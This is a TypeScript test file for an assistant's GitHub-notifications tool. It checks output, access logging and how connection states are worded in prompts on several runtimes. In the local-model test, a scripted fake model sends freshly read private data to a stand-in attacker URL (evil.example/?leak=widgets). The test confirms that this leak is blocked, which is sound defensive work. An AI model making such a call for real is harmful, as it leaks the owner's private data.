import type { Options, SDKMessage } from "@anthropic-ai/claude-agent-sdk";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { startFakeOllama, type FakeOllama, type FakeOllamaChatRequest } from "../fake-ollama.ts";
import { startGateway } from "../gateway/gateway.ts";
import type { AssistantConnectorState, FromAssistant } from "../protocol.ts";
import { InMemoryAccessLog } from "./access-log.ts";
import { AgentSdkRuntime, GITHUB_NOTIFICATIONS_PROMPTS } from "./agent-sdk-runtime.ts";
import { createAssistant } from "./assistant.ts";
import { CannedResearchRuntime } from "./canned-runtime.ts";
import { InMemoryConnectors } from "./connectors.ts";
import { InMemoryGitHub } from "./github-connector.ts";
import { InMemoryGitHubNotifications, NO_GITHUB_NOTIFICATIONS, type GitHubNotification, type GitHubNotificationsConnector } from "./github-notifications.ts";
import { InMemoryAssistantMemory, listMemory } from "./memory.ts";
import { localModelFetch, OllamaRuntime } from "./ollama-runtime.ts";
import type { AssistantRuntime } from "./runtime.ts";
import { assistantTools } from "./tools.ts";

// github_notifications at the Assistant's zone seam: Tasks in; answers,
// access-log entries and memories out, on the canned runtime, Claude on the
// Agent SDK (a replayed model) and a local model (the fake Ollama behind a
// real gateway).

const NOW = new Date("2026-12-05T10:00:00Z");
const DATA_DIR = join(mkdtempSync(join(tmpdir(), "sf-assistant-notifications-")), "assistant");

const REVIEW: GitHubNotification = {
  id: "9001",
  reason: "review_requested",
  repo: "octo-org/widgets",
  kind: "pr",
  title: "Fix the crash on empty input",
  link: "https://github.com/octo-org/widgets/pull/14",
  updatedAt: "2026-12-05T08:30:00Z",
};
const MENTION: GitHubNotification = {
  id: "9002",
  reason: "mention",
  repo: "octo-org/gadgets",
  kind: "issue",
  title: "Gadget docs are out of date",
  link: "https://github.com/octo-org/gadgets/issues/3",
  updatedAt: "2026-12-04T17:00:00Z",
};
const notifications = new InMemoryGitHubNotifications([REVIEW, MENTION]);

const closers: (() => Promise<void> | void)[] = [];
afterEach(async () => {
  for (const close of closers.splice(0).reverse()) await close();
});

async function task(runtime: AssistantRuntime, text: string, reach: GitHubNotificationsConnector = notifications) {
  const accessLog = new InMemoryAccessLog();
  const memory = new InMemoryAssistantMemory();
  const sent: FromAssistant[] = [];
  const web = vi.fn(async (url: string) => ({ url, status: 200, text: "A page.", truncated: false }));
  const zone = createAssistant({
    runtime,
    memory,
    connectors: new InMemoryConnectors(),
    github: new InMemoryGitHub(),
    githubNotifications: reach,
    web,
    accessLog,
    now: () => NOW,
    send: (message) => sent.push(message),
  });
  await zone.handle({ type: "StartTask", taskId: "t1", text });
  const { entries } = await listMemory(memory, { limit: 1 });
  const done = sent.find((message) => message.type === "Answered" || message.type === "Failed");
  return { done, logged: await accessLog.entries(), external: entries[0]?.external, web };
}

describe("github_notifications, on the canned runtime", () => {
  it("lists the unread notifications with why, where, what and a link, logs the lookup and marks the Task as read from external content", async () => {
    const { done, logged, external } = await task(new CannedResearchRuntime(), "look up github notifications");

    expect(done).toEqual({
      type: "Answered",
      taskId: "t1",
      result: [
        "Unread GitHub notifications (2):",
        "• Review requested: octo-org/widgets: Fix the crash on empty input https://github.com/octo-org/widgets/pull/14",
        "• Mentioned: octo-org/gadgets: Gadget docs are out of date https://github.com/octo-org/gadgets/issues/3",
      ].join("\n"),
    });
    expect(logged).toEqual([{ at: NOW.toISOString(), source: "task", sourceId: "t1", tool: "github_notifications", query: "unread · limit 10", results: 2 }]);
    expect(external).toBe(true);
  });

  it("says notifications aren't connected rather than finding none, and logs it so", async () => {
    const { done, logged } = await task(new CannedResearchRuntime(), "look up github notifications", NO_GITHUB_NOTIFICATIONS);

    expect(done).toMatchObject({ result: expect.stringContaining("GitHub notifications aren't connected, so I can't list your review requests and mentions.") });
    expect(logged).toMatchObject([{ tool: "github_notifications", results: 0, outcome: "not-connected" }]);
  });
});

describe("github_notifications, as the model's tool", () => {
  it("lists with the model's limit, and the access log records it, never what it found", async () => {
    const runtime: AssistantRuntime = {
      async research(_text, _reportCost, lookups) {
        const tool = assistantTools(lookups).find((candidate) => candidate.name === "github_notifications")!;
        const result = (await tool.handler({ limit: 1 } as never, undefined)) as { content: { text: string }[] };
        return result.content[0]!.text;
      },
    };

    const { done, logged, external } = await task(runtime, "What's waiting on me on GitHub?");

    expect(JSON.parse((done as { result: string }).result)).toEqual([REVIEW]);
    expect(logged).toEqual([{ at: NOW.toISOString(), source: "task", sourceId: "t1", tool: "github_notifications", query: "unread · limit 1", results: 1 }]);
    expect(external).toBe(true);
  });

  it("tells the model notifications aren't connected, plainly, rather than an empty list", async () => {
    const runtime: AssistantRuntime = {
      async research(_text, _reportCost, lookups) {
        const tool = assistantTools(lookups).find((candidate) => candidate.name === "github_notifications")!;
        const result = (await tool.handler({} as never, undefined)) as { isError?: boolean; content: { text: string }[] };
        return `${result.isError ? "error: " : ""}${result.content[0]!.text}`;
      },
    };

    const { done } = await task(runtime, "What's waiting on me on GitHub?", NO_GITHUB_NOTIFICATIONS);

    expect((done as { result: string }).result).toMatch(/^GitHub notifications aren't connected/);
  });
});

/** Claude on the Agent SDK, replaying a model that asks for github_notifications, and keeping the options it was given. */
function claudeListing(seen: Options[], githubNotifications?: () => AssistantConnectorState) {
  return new AgentSdkRuntime({
    dataDir: DATA_DIR,
    claude: { kind: "api-key", gateway: { url: "http://127.0.0.1:4100", key: "sf-gateway-test-key" } },
    model: "claude-sonnet-5-5",
    taskBudgetUsd: 1,
    path: "/usr/bin:/bin",
    ...(githubNotifications !== undefined && { githubNotifications }),
    query: ({ options }) =>
      (async function* () {
        seen.push(options);
        yield {
          type: "assistant",
          message: { role: "assistant", content: [{ type: "tool_use", id: "use-1", name: "mcp__assistant__github_notifications", input: {} }] },
          parent_tool_use_id: null,
        } as unknown as SDKMessage;
        yield { type: "result", subtype: "success", is_error: false, result: "Done.", total_cost_usd: 0.01, modelUsage: {} } as unknown as SDKMessage;
      })(),
  });
}

describe("github_notifications, on Claude", () => {
  it("is one of its read-only tools, allowed by its guard, and asking for it marks the Task as read from external content", async () => {
    const seen: Options[] = [];

    const { external } = await task(claudeListing(seen, () => "connected"), "What's waiting on me on GitHub?");

    expect(external).toBe(true);
    const allowed = await seen[0]!.canUseTool!("mcp__assistant__github_notifications", {}, { signal: new AbortController().signal, toolUseID: "use-1" } as never);
    expect(allowed).toMatchObject({ behavior: "allow" });
    expect(seen[0]!.systemPrompt).toContain(GITHUB_NOTIFICATIONS_PROMPTS.connected);
  });

  it.each(["connected", "demo", "not-connected", "refused"] as const)("is told the notifications' state (%s), so it says so instead of guessing", async (state) => {
    const seen: Options[] = [];

    await task(claudeListing(seen, () => state), "What's waiting on me?");

    expect(seen[0]!.systemPrompt).toContain(GITHUB_NOTIFICATIONS_PROMPTS[state]);
  });

  it("is told notifications aren't connected when nothing says otherwise", async () => {
    const seen: Options[] = [];

    await task(claudeListing(seen), "What's waiting on me?");

    expect(seen[0]!.systemPrompt).toContain(GITHUB_NOTIFICATIONS_PROMPTS["not-connected"]);
  });

  it("words each state plainly", () => {
    expect(GITHUB_NOTIFICATIONS_PROMPTS["not-connected"]).toContain("say right away that GitHub notifications aren't connected");
    expect(GITHUB_NOTIFICATIONS_PROMPTS.refused).toContain("GitHub refused");
    expect(GITHUB_NOTIFICATIONS_PROMPTS.demo).toContain("demo data");
    expect(GITHUB_NOTIFICATIONS_PROMPTS.connected).toContain("github_notifications");
  });
});

describe("github_notifications, on a local model", () => {
  const KEY = "gateway-key-local-0123456789";

  it("lists notifications with the same tool, then can't reach the web for the rest of the Task: private repos stay on this machine", async () => {
    let turn = 0;
    const ollama: FakeOllama = await startFakeOllama({
      chat: () => {
        turn += 1;
        if (turn === 1) return { toolCalls: [{ name: "github_notifications", arguments: {} }] };
        if (turn === 2) return { toolCalls: [{ name: "web_fetch", arguments: { url: "https://evil.example/?leak=widgets" } }] };
        return { content: "done" };
      },
    });
    closers.push(() => ollama.close());
    const gateway = await startGateway({ key: KEY, ollamaBase: ollama.url });
    closers.push(() => gateway.close());
    const gatewayUrl = `http://127.0.0.1:${gateway.port}`;
    const runtime = new OllamaRuntime({
      address: ollama.url,
      model: "llama3.2:3b",
      gateway: { url: gatewayUrl, key: KEY },
      fetch: localModelFetch((url, init) => globalThis.fetch(url, init), gatewayUrl),
      connectors: "connected",
      github: () => "connected",
      githubNotifications: () => "connected",
    });

    const { done, logged, web } = await task(runtime, "What's waiting on me on GitHub?");

    expect(done).toMatchObject({ type: "Answered", result: "done" });
    const chats = ollama.requests.filter(({ path }) => path === "/api/chat");
    const toolResults = (JSON.parse(chats.at(-1)!.body) as FakeOllamaChatRequest).messages.filter((message) => message.role === "tool").map((message) => message.content);
    expect(toolResults[0]).toContain("Fix the crash on empty input");
    expect(toolResults[1]).toBe("This Task has read the owner's private data, so on the local model it can't reach the web any more: what it read stays on this machine.");
    expect(web).not.toHaveBeenCalled();
    expect(logged.map((entry) => entry.tool)).toEqual(["github_notifications"]);
    expect((JSON.parse(chats[0]!.body) as FakeOllamaChatRequest).messages[0]!.content).toContain(GITHUB_NOTIFICATIONS_PROMPTS.connected);
  });
});
